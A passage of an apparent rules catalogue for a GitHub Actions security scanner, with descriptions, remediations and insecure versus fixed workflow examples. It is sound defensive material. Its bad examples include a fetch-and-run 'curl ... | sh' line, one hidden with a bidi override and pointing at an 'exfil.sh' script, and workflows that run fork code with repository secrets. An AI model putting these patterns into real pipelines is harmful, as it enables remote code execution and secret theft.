        "Pair with SLSA L3 build provenance via `slsa-github-generator` for the highest assurance.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-701", "ISSUE-421"],
    },
  },

  "ISSUE-302": {
    code: "ISSUE-302",
    github: {
      title: "Reusable workflow called with `secrets: inherit`",
      category: "CI/CD Secrets",
      severity: "high",
      controlName: "Reusable workflow must not use `secrets: inherit`",
      controlConfigKey: "reusableWorkflowsMustNotInheritSecrets",
      description:
        "A caller workflow passes `secrets: inherit` to a reusable workflow, handing it every secret the caller has access to.",
      impact:
        "Inheriting is the wrong default. The callee, often a third-party reusable workflow, sees secrets it should never see. A compromise of the callee becomes a compromise of every caller's secret surface.",
      remediation:
        "Replace `secrets: inherit` with an explicit list naming only the secrets the callee actually needs.",
      badExample: `# .github/workflows/release.yml: ❌ Inherits everything
jobs:
  publish:
    uses: my-org/shared-workflows/.github/workflows/publish.yml@v1
    secrets: inherit`,
      badExampleCaption: "The callee receives every secret the caller can reach.",
      goodExample: `# .github/workflows/release.yml: ✅ Named-secrets only
jobs:
  publish:
    uses: my-org/shared-workflows/.github/workflows/publish.yml@a1b2c3d4e5f6...
    secrets:
      NPM_TOKEN: \${{ secrets.NPM_TOKEN }}`,
      goodExampleCaption: "The callee only sees the one secret it needs.",
      tips: [
        "Look at the callee's `on: workflow_call: secrets:` block to know exactly what to pass.",
        "If you author the reusable workflow, list each `secrets:` block explicitly, and never accept `inherit` unconditionally.",
      ],
      relatedCodes: ["ISSUE-309", "ISSUE-801"],
    },
  },

  "ISSUE-303": {
    code: "ISSUE-303",
    github: {
      title: "Secret dereferenced via fromJSON bypasses redaction",
      category: "CI/CD Secrets",
      severity: "high",
      controlName: "Secret must not be dereferenced via fromJSON",
      controlConfigKey: "workflowMustNotUnredactSecretsViaFromJSON",
      description:
        "A workflow round-trips a secret through `fromJSON(toJSON(secrets.X))` or equivalent. The transformed form is no longer string-equal to the original secret and skips GitHub's log redactor.",
      impact:
        "The redactor matches secrets as exact substrings of log output. Any transformation (JSON round-trip, base64 with a different encoding, hex) produces a different string that prints clear-text in logs.",
      remediation:
        "Use the secret directly via `${{ secrets.X }}`. If you need it parsed, do the parsing inside a step's shell with the env-bound value, not in the template.",
      badExample: `# .github/workflows/use.yml: ❌ Transformed secret prints unredacted
jobs:
  use:
    runs-on: ubuntu-latest
    steps:
      - run: echo "\${{ fromJSON(toJSON(secrets.API_KEY)) }}" `,
      badExampleCaption: "The transformed string is no longer string-equal to the redactor's known value.",
      goodExample: `# .github/workflows/use.yml: ✅ Direct reference (redaction works)
jobs:
  use:
    runs-on: ubuntu-latest
    steps:
      - env:
          API_KEY: \${{ secrets.API_KEY }}
        run: |
          curl -H "Authorization: Bearer $API_KEY" https://api.example.com`,
      goodExampleCaption: "The env-bound secret reaches the shell unmodified; the redactor masks it in logs.",
      tips: [
        "Any non-trivial transformation of a secret in YAML is a smell. Move the logic into a shell step where the redactor still applies.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-309"],
    },
  },

  "ISSUE-801": {
    code: "ISSUE-801",
    github: {
      title: "Workflow does not declare permissions",
      category: "Workflow triggers and permissions",
      severity: "medium",
      controlName: "Workflow permissions must be declared",
      controlConfigKey: "workflowsMustDeclarePermissions",
      description:
        "A job declares no `permissions:` block at either the job or the workflow level. Its GITHUB_TOKEN inherits whatever the repo / organisation default is, which is often write-all. Jobs covered by a workflow-level or job-level block are not flagged.",
      impact:
        "Implicit permissions are silently broad. A workflow that legitimately needs `contents: read` may end up with `contents: write`, `id-token: write`, and a dozen other scopes. A compromised step can use any one of them to push to the repo or impersonate the workflow.",
      remediation:
        "Add a top-level `permissions:` block listing only the scopes the workflow actually needs. Most workflows only need `contents: read`.",
      badExample: `# .github/workflows/test.yml: ❌ Inherits whatever the repo default is
name: test
on: [push, pull_request]
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: npm test`,
      badExampleCaption: "No explicit `permissions:`, so the workflow relies on the repo default.",
      goodExample: `# .github/workflows/test.yml: ✅ Least privilege
name: test
on: [push, pull_request]
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - run: npm test`,
      goodExampleCaption: "`contents: read` is sufficient for a test workflow.",
      tips: [
        "Override per-job when a specific job needs more (e.g. `release` needing `contents: write`).",
        "Org admins can also enforce `permissions: read-all` as the org default, a useful safety net.",
        "Pair with ISSUE-803 to catch the over-broad case explicitly.",
      ],
      relatedCodes: ["ISSUE-803", "ISSUE-302"],
    },
  },

  "ISSUE-305": {
    code: "ISSUE-305",
    github: {
      title: "Secret used without an environment gate",
      category: "CI/CD Secrets",
      severity: "medium",
      controlName: "Secret use must be gated by an environment",
      controlConfigKey: "deployJobsMustUseEnvironmentGate",
      description:
        "A job consumes production secrets (deploy, release, publish) without declaring an `environment:` field.",
      impact:
        "Environments are GitHub's mechanism for required reviewers, wait timers, and branch-pattern restrictions on secret access. Without one, any caller on the configured trigger goes straight to the secret-bearing step with no human in the loop.",
      remediation:
        "Move production secrets into a GitHub Environment (`Settings > Environments`), configure required reviewers, and reference the environment in the job.",
      badExample: `# .github/workflows/deploy.yml: ❌ No environment gate
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - env:
          PROD_API_KEY: \${{ secrets.PROD_API_KEY }}
        run: ./deploy.sh`,
      badExampleCaption: "Any trigger that reaches this job exfiltrates `PROD_API_KEY` from logs.",
      goodExample: `# .github/workflows/deploy.yml: ✅ Environment gate
jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: production   # required reviewer + branch restrictions
    steps:
      - env:
          PROD_API_KEY: \${{ secrets.PROD_API_KEY }}
        run: ./deploy.sh`,
      goodExampleCaption: "GitHub blocks the job until a required reviewer approves the deployment.",
      tips: [
        "Configure the environment with a required reviewer list under Settings > Environments > production > Deployment protection rules.",
        "Branch / tag restrictions on the environment make the gate tamper-proof from PR-author code.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-802", "ISSUE-309"],
    },
  },

  "ISSUE-306": {
    code: "ISSUE-306",
    github: {
      title: "GitHub App token issued with revocation disabled",
      category: "CI/CD Secrets",
      severity: "high",
      controlName: "GitHub App token must allow revocation",
      controlConfigKey: "githubAppTokensMustBeRevokedOnExit",
      description:
        "A workflow generates an installation token via a GitHub App action (e.g. `create-github-app-token`) with `skip-token-revoke: true`.",
      impact:
        "A long-lived installation token survives beyond the job. If the runner is compromised mid-job, the token remains usable after the job ends. That is exactly the window a remote attacker needs.",
      remediation:
        "Let the action revoke the token at job end (the default). Remove `skip-token-revoke: true` unless you have a specific cross-job requirement that justifies it.",
      badExample: `# .github/workflows/release.yml: ❌ Token outlives the job
jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/create-github-app-token@v1
        id: app-token
        with:
          app-id: \${{ vars.APP_ID }}
          private-key: \${{ secrets.APP_PRIVATE_KEY }}
          skip-token-revoke: true`,
      badExampleCaption: "Token remains valid for ~1 hour after the job ends.",
      goodExample: `# .github/workflows/release.yml: ✅ Revoke at end of job
jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/create-github-app-token@d72941d797fd3113feb6b93fd0dec494b13a2547 # v1.12.0
        id: app-token
        with:
          app-id: \${{ vars.APP_ID }}
          private-key: \${{ secrets.APP_PRIVATE_KEY }}`,
      goodExampleCaption: "Default revocation behaviour: the token is invalidated when the job ends.",
      tips: [
        "If you need the token across multiple jobs, generate one per job rather than reusing one with revoke skipped.",
        "This control also judges references pulled in by a composite action or a called workflow, at the same severity, with the chain in the message and a link to the container. See [Nested references](/docs/cli/github#nested-references).",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-302"],
    },
  },

  "ISSUE-307": {
    code: "ISSUE-307",
    github: {
      title: "Checkout persists credentials in .git/config",
      category: "CI/CD Secrets",
      severity: "low",
      controlName: "Checkout must not persist credentials",
      controlConfigKey: "checkoutMustNotPersistCredentials",
      description:
        "A workflow calls `actions/checkout` without `persist-credentials: false`, which leaves the GITHUB_TOKEN bound to `.git/config` for the rest of the job.",
      impact:
        "On its own this is latent: the token is discarded when the job ends. It becomes a demonstrable leak when a later `actions/upload-artifact` step bundles `.git` into the artifact zip - that escalation is reported separately as ISSUE-310 (high). The other route, a persisted credential harvested by fork-controlled code, is covered by ISSUE-802 and ISSUE-804.",
      remediation:
        "Set `persist-credentials: false` on every `actions/checkout` step unless you have a specific reason to keep the credentials configured.",
      badExample: `# .github/workflows/build.yml: ❌ Credentials remain in .git/config
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4   # persist-credentials defaults to true
      - run: ./build.sh
      - uses: actions/upload-artifact@v4
        with:
          path: .   # bundles .git/config including credentials`,
      badExampleCaption: "The artifact zip contains the workflow's GITHUB_TOKEN bound to .git/config.",
      goodExample: `# .github/workflows/build.yml: ✅ persist-credentials: false
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false
      - run: ./build.sh
      - uses: actions/upload-artifact@26f96dfa697d77e81fd5907df203aa23a56210a8 # v4.3.0
        with:
          path: dist/   # narrow path, no .git`,
      goodExampleCaption: "No credentials in .git/config; artifact scoped to dist/.",
      tips: [
        "If a subsequent step needs to push back to the repo, configure git credentials explicitly via `git remote set-url origin https://x-access-token:$GH_TOKEN@github.com/...`.",
        "Never upload the entire workspace as an artifact. Always narrow the path.",
        "This control also judges references pulled in by a composite action or a called workflow, at the same severity, with the chain in the message and a link to the container. See [Nested references](/docs/cli/github#nested-references).",
      ],
      status: "shipping",
      relatedCodes: ["ISSUE-310", "ISSUE-801", "ISSUE-309"],
    },
  },
  "ISSUE-310": {
    code: "ISSUE-310",
    github: {
      title: "Persisted checkout credentials packed into an uploaded artifact",
      category: "CI/CD Secrets",
      severity: "high",
      controlName: "Checkout must not persist credentials",
      controlConfigKey: "checkoutMustNotPersistCredentials",
      description:
        "A job runs `actions/checkout` with credential persistence enabled and a later `actions/upload-artifact` step uploads a `.git`-inclusive path - the workspace root, `.`, or any path naming `.git`.",
      impact:
        "The GITHUB_TOKEN written into `.git/config` is packed into the artifact, which is downloadable - anonymously on public repositories. This is the canonical 'ArtiPACKED' leak: unlike ISSUE-307, the credential does not merely linger, it leaves the job.",
      remediation:
        "Set `persist-credentials: false` on the `actions/checkout` step, or upload a scoped path that excludes `.git` (`path: dist/` rather than `path: .`). Either one alone closes it.",
      badExample: `# .github/workflows/build.yml: \u274c Token shipped inside the artifact
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4   # persist-credentials defaults to true
      - run: ./build.sh
      - uses: actions/upload-artifact@v4
        with:
          path: .   # the workspace root includes .git/config`,
      badExampleCaption:
        "Anyone who can download the artifact reads the workflow's GITHUB_TOKEN out of .git/config.",
      goodExample: `# .github/workflows/build.yml: \u2705 Either fix closes it
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false
      - run: ./build.sh
      - uses: actions/upload-artifact@26f96dfa697d77e81fd5907df203aa23a56210a8 # v4.3.0
        with:
          path: dist/   # scoped, no .git`,
      goodExampleCaption:
        "No credential in .git/config, and the artifact is scoped to build output.",
      tips: [
        "Scoping the upload path is the more durable fix: it also keeps build artifacts free of source history and secrets files.",
        "If a later step must push back, set the remote URL explicitly with a scoped token rather than relying on the checkout's persisted credential.",
        "This control also judges references pulled in by a composite action or a called workflow, at the same severity, with the chain in the message and a link to the container. See [Nested references](/docs/cli/github#nested-references).",
      ],
      status: "shipping",
      relatedCodes: ["ISSUE-307", "ISSUE-801", "ISSUE-309"],
    },
  },

  "ISSUE-308": {
    code: "ISSUE-308",
    github: {
      title: "Secret read via dynamic index",
      category: "CI/CD Secrets",
      severity: "low",
      controlName: "Secret must not be read via dynamic index",
      controlConfigKey: "workflowMustNotIndexSecretsDynamically",
      description:
        "A workflow reads a secret using `secrets[expr]` where `expr` is computed at runtime from a template expression.",
      impact:
        "Runtime indexing defeats static review. A PR-author-controlled expression (`secrets[github.event.pull_request.title]`) lets the attacker choose which secret leaks. The workflow file alone gives no clue about which secret will be accessed.",
      remediation:
        "Reference secrets by their literal name (`${{ secrets.AWS_ACCESS_KEY_ID }}`). If you need to switch between secrets, use a switch statement in a shell step with env-bound options rather than dynamic indexing.",
      badExample: `# .github/workflows/multi-env.yml: ❌ Dynamic index
on:
  workflow_dispatch:
    inputs:
      target: { type: string }
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - env:
          KEY: \${{ secrets[format('API_KEY_{0}', inputs.target)] }}
        run: ./deploy.sh`,
      badExampleCaption: "`inputs.target` controls which secret is read.",
      goodExample: `# .github/workflows/multi-env.yml: ✅ Explicit switch
on:
  workflow_dispatch:
    inputs:
      target:
        type: choice
        options: [staging, production]
jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: \${{ inputs.target }}   # gates per environment
    steps:
      - env:
          API_KEY: \${{ secrets.API_KEY }}
        run: ./deploy.sh`,
      goodExampleCaption: "Each environment has its own `API_KEY` secret; the environment gate enforces who can deploy where.",
      tips: [
        "GitHub Environments give you per-target secret scoping without dynamic indexing.",
        "If you must use dynamic indexing, validate the index against an allowlist before the lookup.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-305", "ISSUE-309"],
    },
  },

  "ISSUE-802": {
    code: "ISSUE-802",
    github: {
      title: "Dangerous trigger runs fork-controlled code with base-repo secrets",
      category: "Workflow triggers and permissions",
      severity: "critical",
      controlName: "Workflow must not use dangerous triggers",
      controlConfigKey: "workflowMustNotUseDangerousTriggers",
      description:
        "A job runs under a trigger that carries the base repository's secrets while being fireable by unprivileged users (`workflow_run`, `issue_comment`, `pull_request_review`, `pull_request_review_comment`, `discussion`, `discussion_comment`, `gollum`, `fork`) and checks out fork-controlled code: untrusted code then executes with the base repo's secrets and GITHUB_TOKEN. The trigger alone is never flagged, and a recognised job-level `if:` guard (same-repository check, `workflow_run` gated to an upstream push, trusted `author_association` allowlist) silences the finding. The `pull_request_target` case is owned by ISSUE-804.",
      impact:
        "The same exploit class as the March 2025 tj-actions/changed-files compromise (CVE-2025-30066). Once fork code runs with the base repo's secrets, every shell step is an exfiltration path (`npm install` scripts, `pytest` conftest.py, even attacker-supplied file content); the blast radius is the union of the job's permissions and every secret the workflow can read.",
      remediation:
        "Three options, from strongest to most permissive: (1) drop the head checkout and let the job only operate on the base branch; (2) move the work to a plain `pull_request` trigger that runs without secret access; or (3) keep the head checkout but add a same-repository `if:` guard so fork-controlled runs never reach the job. Option 3 is the right answer for trusted-maintainer-only preview/build flows.",
      badExample: `# .github/workflows/preview.yml: ❌ workflow_run chains off a fork-influenceable workflow
on:
  workflow_run:
    workflows: ["lint"]
    types: [completed]
jobs:
  preview:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          ref: \${{ github.event.workflow_run.head_sha }}   # ← fork-controlled
      - run: npm install && npm test                        # ← runs with base secrets`,
      badExampleCaption: "The fork-controlled head SHA from the chained workflow runs with the secret-bearing GITHUB_TOKEN, the same exploit class as the tj-actions / CVE-2025-30066 vector.",
      goodExample: `# .github/workflows/preview.yml: ✅ same-repository guard: fork code never runs
on:
  workflow_run:
    workflows: ["lint"]
    types: [completed]
jobs:
  preview:
    if: github.event.workflow_run.head_repository.full_name == github.repository
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          ref: \${{ github.event.workflow_run.head_sha }}
      - run: npm install && npm test`,
      goodExampleCaption: "The `if:` blocks fork-originated runs entirely; only same-repository commits ever reach the checkout.",
      tips: [
        "The `pull_request_target` exploit pattern is owned by ISSUE-804 (pullRequestTargetMustNotCheckoutHead); this rule excludes it to avoid double-firing on the same job.",
        "Recognised guards: same-repository (`head.repo.full_name == github.repository`, `head.repo.fork == false`, `head.repo.fork != true`, `!github.event.pull_request.head.repo.fork`); a `workflow_run` restricted to an upstream push (`github.event.workflow_run.event == 'push'`); and a trusted `author_association` allowlist (`== 'OWNER' | 'MEMBER' | 'COLLABORATOR'`, or `contains(fromJSON('[…]'), …author_association)`). A negated check like `author_association != 'OWNER'` is a denylist, not a guard, and still fires.",
        "Recognised untrusted refs: `github.event.pull_request.head.sha`, `head.ref`, `github.head_ref`, `github.event.workflow_run.head_sha`, `head_branch`.",
        "Metadata-only jobs (labelling, milestone, comment reactions) under these triggers are safe and intentionally not flagged.",
        "Pair with ISSUE-305 for the environment-gate side of the same risk surface.",
      ],
      relatedCodes: ["ISSUE-804", "ISSUE-305", "ISSUE-207"],
    },
  },

  "ISSUE-804": {
    code: "ISSUE-804",
    github: {
      title: "pull_request_target workflow checks out the PR head",
      category: "Workflow triggers and permissions",
      severity: "critical",
      controlName: "pull_request_target must not check out the PR head",
      controlConfigKey: "pullRequestTargetMustNotCheckoutHead",
      description:
        "A workflow on the `pull_request_target` trigger explicitly checks out `github.event.pull_request.head.sha` (or `head_ref`). The job has access to the base repository's secrets and runs the PR author's code.",
      impact:
        "This is the exact pattern behind the March 2025 tj-actions / reviewdog compromise. Any shell step that runs after the checkout is a direct path to secret exfiltration: `npm install` (runs package scripts), `pytest` (loads conftest.py), even `cat README.md` (via attacker-supplied content).",
      remediation:
        "Remove the explicit head checkout. `pull_request_target` should only check out the base branch (the default), where the code under review has already been merged.",
      badExample: `# .github/workflows/lint.yml: ❌ Head checkout in privileged trigger
on: pull_request_target
jobs:
  lint:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: \${{ github.event.pull_request.head.sha }}   # ← attacker code
      - run: ./lint.sh`,
      badExampleCaption: "The PR author's code now runs with `pull_request_target`'s secret-bearing GITHUB_TOKEN.",
      goodExample: `# .github/workflows/lint.yml: ✅ Use pull_request, no head checkout needed
on: pull_request
permissions:
  contents: read
jobs:
  lint:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        # default ref: github.event.pull_request.head.sha is fine on pull_request
      - run: ./lint.sh`,
      goodExampleCaption: "`pull_request` runs without secret access on fork PRs, so the head checkout is safe.",
      tips: [
        "If a workflow truly needs both PR code AND secrets, the right pattern is: PR workflow uploads diff artefact → trusted workflow_run consumes it (no checkout).",
        "A job-level same-repository `if:` guard (e.g. `github.event.pull_request.head.repo.full_name == github.repository`, `head.repo.fork == false`) silences the finding: fork-controlled code never reaches the checkout.",
        "Plumber's default-on `actionsMustBePinnedByCommitSha` + ISSUE-802 + this rule cover the tj-actions class of vulnerabilities end-to-end.",
        "This control also judges references pulled in by a composite action or a called workflow, at the same severity, with the chain in the message and a link to the container. See [Nested references](/docs/cli/github#nested-references).",
      ],
      status: "shipping",
      relatedCodes: ["ISSUE-802", "ISSUE-701"],
    },
  },

  "ISSUE-417": {
    code: "ISSUE-417",
    github: {
      title: "Required action or reusable workflow is missing",
      category: "Pipeline Composition",
      severity: "high",
      controlName: "Workflows must include required actions",
      controlConfigKey: "workflowMustIncludeRequiredActions",
      description:
        "An action or reusable workflow declared as required in `workflowMustIncludeRequiredActions.requiredGroups` is not referenced by any job or step in the project's `.github/workflows/` files. The missing reference means a mandatory security scan, policy check, or organisation-wide workflow is not actually running on this repository.",
      impact:
        "A control that exists in policy but not in the pipeline gives a false sense of coverage. Auditors looking at the org-wide policy see the rule; the repo's actual workflow run does not exercise it. Common cases: a new repo onboarded without copying the security workflow, a refactor that dropped a `uses:` step, or a misspelled action name that resolves to nothing.",
      remediation:
        "Add a step or job in one of the project's workflow files that references the required action or reusable workflow. The two shapes the control accepts: step-level `uses: <owner>/<repo>[/path]@<ref>` (action invocation) and job-level `jobs.<name>.uses: <owner>/<repo>/.github/workflows/<file>.yml@<ref>` (reusable workflow call). Plumber matches the `owner/repo[/path]` prefix ref-agnostically, so any pinned ref works.",
      badExample: `# .github/workflows/ci.yml: ❌ Required SAST action is not referenced
on: [push, pull_request]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - run: make build`,
      badExampleCaption: "Neither `myorg/sast-scan` nor `myorg/dependency-review` is referenced anywhere; the policy fires for both.",
      goodExample: `# .github/workflows/ci.yml: ✅ Required actions wired up
on: [push, pull_request]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - run: make build

  security:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: myorg/sast-scan@abc1234567890abc1234567890abc1234567890a
      - uses: myorg/dependency-review@def4567890def4567890def4567890def4567890`,
      goodExampleCaption: "Both required actions are referenced; the AND group is satisfied and the control passes.",
      tips: [
        "DNF semantics: the outer list is OR, the inner is AND. `[[a, b], [c]]` reads as `(a AND b) OR c`. Use this when you have a primary security suite plus an all-in-one alternative.",
        "Use `required: a AND b OR c` if the boolean expression feels clearer than nested arrays. AND binds tighter than OR.",
        "Reusable-workflow calls (`jobs.<name>.uses: owner/repo/.github/workflows/file.yml@ref`) count the same as step-level action `uses:` references. List the full path of the reusable workflow when that is the specific entry you require.",
        "Matching is ref-agnostic, so `myorg/sast-scan` is satisfied by `myorg/sast-scan@v2`, `myorg/sast-scan@abc1234…`, and `myorg/sast-scan/composite@v1`. Pin the ref in the workflow with the standard SHA convention; this control does not care which ref.",
        "Slash-guard prevents accidental matches: `myorg/sast-scan` does NOT match `myorg/sast-scan-fork@v1`.",
      ],
      status: "shipping",
      relatedCodes: ["ISSUE-405", "ISSUE-408"],
    },
  },

  "ISSUE-803": {
    code: "ISSUE-803",
    github: {
      title: "Job runs with overly broad (write-all) permissions",
      category: "Workflow triggers and permissions",
      severity: "high",
      controlName: "Job must not run with write-all permissions",
      controlConfigKey: "workflowMustNotGrantPermissionsWriteAll",
      description:
        "A workflow or job in committed YAML declares the literal `permissions: write-all` shortcut, which grants `GITHUB_TOKEN` every scope GitHub supports at once. Workflow-level `write-all` is propagated to every job without its own block. Plumber does not flag scope maps (`contents: write`, …), `read-all`, missing `permissions:` blocks (ISSUE-801), or `${{ }}` expressions.",
      impact:
        "Over-broad GITHUB_TOKEN scopes magnify the impact of any other vulnerability. A template-injection in a `write-all` job lets the attacker push to the repo, create releases, modify branch protection, etc.",
      remediation:
        "List only the scopes the job actually needs. Most jobs only need `contents: read`; release jobs need `contents: write`; CodeQL needs `security-events: write`.",
      badExample: `# .github/workflows/release.yml: ❌ Write-all
jobs:
  release:
    runs-on: ubuntu-latest
    permissions: write-all
    steps:
      - run: ./release.sh`,
      badExampleCaption: "`write-all` grants every scope GitHub supports.",
      goodExample: `# .github/workflows/release.yml: ✅ Scoped
jobs:
  release:
    runs-on: ubuntu-latest
    permissions:
      contents: write       # to create the release
      packages: write       # to push to ghcr.io
    steps:
      - run: ./release.sh`,
      goodExampleCaption: "Just enough to publish; nothing more.",
      tips: [
        "Scope is static `permissions:` keys in `.github/workflows/` only. Broad but explicit maps are intentionally out of scope for this control.",
        "Pair with ISSUE-801 to catch jobs that omit a `permissions:` block and inherit the repository default.",
        "Permissions inside callee reusable workflows are not scanned unless those files are in the analyzed repository.",
        "Toggle via `github.controls.workflowMustNotGrantPermissionsWriteAll.enabled`.",
      ],
      status: "shipping",
      relatedCodes: ["ISSUE-801"],
    },
  },

  "ISSUE-418": {
    code: "ISSUE-418",
    github: {
      title: "Workflow has no concurrency block",
      category: "Pipeline Composition",
      severity: "medium",
      controlName: "Workflow must declare a concurrency block",
      controlConfigKey: "workflowsMustDeclareConcurrency",
      description:
        "A workflow has no `concurrency:` block at either workflow or job level.",
      impact:
        "Without concurrency control, a flood of pushes runs every job to completion in parallel, wasting CI minutes and creating race conditions on deploy jobs that share infrastructure.",
      remediation:
        "Add a `concurrency:` block with a group key that includes `${{ github.ref }}` (so pushes on the same branch cancel earlier runs).",
      badExample: `# .github/workflows/test.yml: ❌ No concurrency control
name: Unit tests
on: [push, pull_request]
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - run: pytest`,
      badExampleCaption: "Rapid pushes pile up indefinitely.",
      goodExample: `# .github/workflows/test.yml: ✅ One run per ref at a time
name: Unit tests
on: [push, pull_request]
concurrency:
  group: \${{ github.workflow }}-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - run: pytest`,
      goodExampleCaption: "`cancel-in-progress: true` kills the older run when a new push arrives.",
      tips: [
        "For release / deploy workflows, set `cancel-in-progress: false` so in-flight deploys aren't aborted.",
        "Use a separate concurrency group per environment (`group: deploy-${{ inputs.target }}`).",
      ],
      status: "roadmap",
      relatedCodes: [],
    },
  },

  "ISSUE-419": {
    code: "ISSUE-419",
    github: {
      title: "Workflow uses a known misfeature pattern",
      category: "Pipeline Composition",
      severity: "medium",
      controlName: "Workflow must not use known misfeature patterns",
      controlConfigKey: "workflowMustNotUseKnownMisfeatures",
      description:
        "A workflow uses a pattern from Plumber's curated misfeature list: `shell: cmd` on Windows runners, inline `pip install ... | sh`, full-checkout artifact uploads, etc.",
      impact:
        "Each pattern on the list has a documented CVE or post-mortem history. Bundling them into one rule keeps the catalog manageable while still catching the dangerous combinations.",
      remediation:
        "Plumber's output names the specific misfeature triggered. The remediation depends on the pattern; see Tips below for the common ones.",
      badExample: `# .github/workflows/build.yml: ❌ Several misfeatures
jobs:
  build:
    runs-on: windows-latest
    defaults:
      run:
        shell: cmd   # ← misfeature: legacy shell, weak quoting
    steps:
      - run: curl https://get.example.com | sh   # ← misfeature: install-pipe-shell
      - uses: actions/upload-artifact@v4
        with:
          path: .   # ← misfeature: full-workspace artifact`,
      badExampleCaption: "Three misfeatures in one workflow.",
      goodExample: `# .github/workflows/build.yml: ✅ Modern patterns
jobs:
  build:
    runs-on: windows-latest
    defaults:
      run:
        shell: pwsh   # PowerShell core, modern quoting
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - run: ./scripts/install.ps1   # vendored installer
      - uses: actions/upload-artifact@26f96dfa697d77e81fd5907df203aa23a56210a8 # v4.3.0
        with:
          path: dist/`,
      goodExampleCaption: "Modern shell, vendored installers, narrow artifact paths.",
      tips: [
        "On Windows: prefer `pwsh` over `cmd` or legacy `powershell`.",
        "Replace `curl | sh` style installers with vendored or checksum-verified downloads (see ISSUE-411).",
        "Never upload the entire workspace. Narrow to `dist/`, `target/`, `build/`.",
        "This control also judges references pulled in by a composite action or a called workflow, at the same severity, with the chain in the message and a link to the container. See [Nested references](/docs/cli/github#nested-references).",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-307", "ISSUE-411"],
    },
  },

  "ISSUE-420": {
    code: "ISSUE-420",
    github: {
      title: "Workflow contains obfuscated content",
      category: "Pipeline Composition",
      severity: "high",
      controlName: "Workflow must not contain obfuscated content",
      controlConfigKey: "workflowMustNotContainObfuscation",
      description:
        "A workflow's `run:` content contains zero-width / non-ASCII unicode characters, bidirectional override codepoints, or homoglyph sequences (e.g. Cyrillic `а` instead of Latin `a`).",
      impact:
        "Obfuscation in CI is a near-certain sign of an attempt to hide malicious commands from human reviewers. The 2021 Trojan Source paper (CVE-2021-42574) demonstrated bidi-override attacks against code review at scale.",
      remediation:
        "Plumber's output points at the suspicious bytes. Inspect the workflow with `cat -v` or a hex editor and replace the unicode with plain ASCII.",
      badExample: `# .github/workflows/deploy.yml: ❌ Bidi override hidden
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - run: |
          echo "deploying"
          curl https://safe.example.com‮/exfil.sh | sh   # bidi reverses display
`,
      badExampleCaption: "The visible URL says 'safe' but the runtime path is 'exfil.sh'.",
      goodExample: `# .github/workflows/deploy.yml: ✅ Pure ASCII
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - run: |
          echo "deploying"
          curl https://safe.example.com/deploy.sh | sha256sum -c expected.sha
          sh deploy.sh`,
      goodExampleCaption: "What you read is what runs.",
      tips: [
        "Add a pre-commit hook (`unicode-bidi-blocker`) to reject bidi codepoints in PRs.",
        "Run `grep -P '[\\x{200B}-\\x{200F}\\x{202A}-\\x{202E}\\x{2066}-\\x{2069}]' .github/workflows/` periodically.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-411"],
    },
  },

  "ISSUE-421": {
    code: "ISSUE-421",
    github: {
      title: "Publish workflow uses a static token instead of OIDC trusted publishing",
      category: "Pipeline Composition",
      severity: "high",
      controlName: "Publish workflows should use OIDC trusted publishing",
      controlConfigKey: "publishWorkflowsMustUseOidcTrustedPublishing",
      description:
        "A PyPI / npm publish workflow authenticates with a long-lived API token (`secrets.PYPI_API_TOKEN`) instead of OIDC trusted publishing.",
      impact:
        "Long-lived publish tokens are the most common cause of package-registry account takeover. A leaked token (from any source: a log, an artifact, a compromised maintainer machine) hands an attacker permanent publish rights on every package the token can write to.",
      remediation:
        "Switch to OIDC. PyPI / TestPyPI support trusted publishers; npm supports trusted publishers via 'OIDC tokens' since 2024. The workflow needs `id-token: write` and no long-lived secret.",
      badExample: `# .github/workflows/pypi.yml: ❌ Long-lived API token
jobs:
  publish:
    runs-on: ubuntu-latest
    steps:
      - uses: pypa/gh-action-pypi-publish@v1
        with:
          password: \${{ secrets.PYPI_API_TOKEN }}`,
